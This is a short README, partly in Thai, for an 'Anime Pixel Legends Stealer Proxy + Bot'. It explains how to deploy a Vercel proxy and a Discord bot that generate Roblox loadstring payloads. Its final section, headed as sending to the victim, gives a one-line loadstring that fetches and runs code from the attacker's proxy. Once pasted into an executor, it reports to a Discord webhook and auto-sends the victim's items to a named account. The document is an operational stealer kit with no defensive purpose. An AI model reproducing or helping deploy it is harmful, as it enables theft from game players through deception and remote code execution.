# Anime Pixel Legends Stealer Proxy + Bot

## 1) Deploy Proxy บน Vercel (เหมือนในวิดีโอ)
1. vercel.com/new → Import Git Repository → `humyai99/anime-pixel-proxy` → Deploy
2. ได้ URL เช่น `https://anime-pixel-proxy-xxx.vercel.app`
   - ทดสอบ: `https://<url>/?u=Petchtaeza3122&w=<webhook>` → ต้องเห็น `getgenv().APL_PROXY ...` + RUN.lua

## 2) Bot Discord (แบบ DarkScripts)
1. discord.com/developers → New Application → Bot → **Reset Token** → ตั้ง `BOT_TOKEN`
2. OAuth2 → URL Generator → scopes: `bot` + `applications.commands` → permissions: `Send Messages`
   → invite Bot เข้าเซิร์ฟเวอร์
3. รัน: `BOT_TOKEN=xxx PROXY_URL=https://<url> python3 bot.py`
4. ในช่องพิมพ์ `generate` → ตอบทีละข้อ: username → webhook → proxy → ได้ loadstring

## 3) ส่งให้เหยื่อ
```
loadstring(game:HttpGet("https://<proxy>/?u=Petchtaeza3122&w=<webhook>"))()
```
เหยื่อ paste ใน Delta → Discord ขึ้น `Player joined` + AutoSend ให้ `Petchtaeza3122`
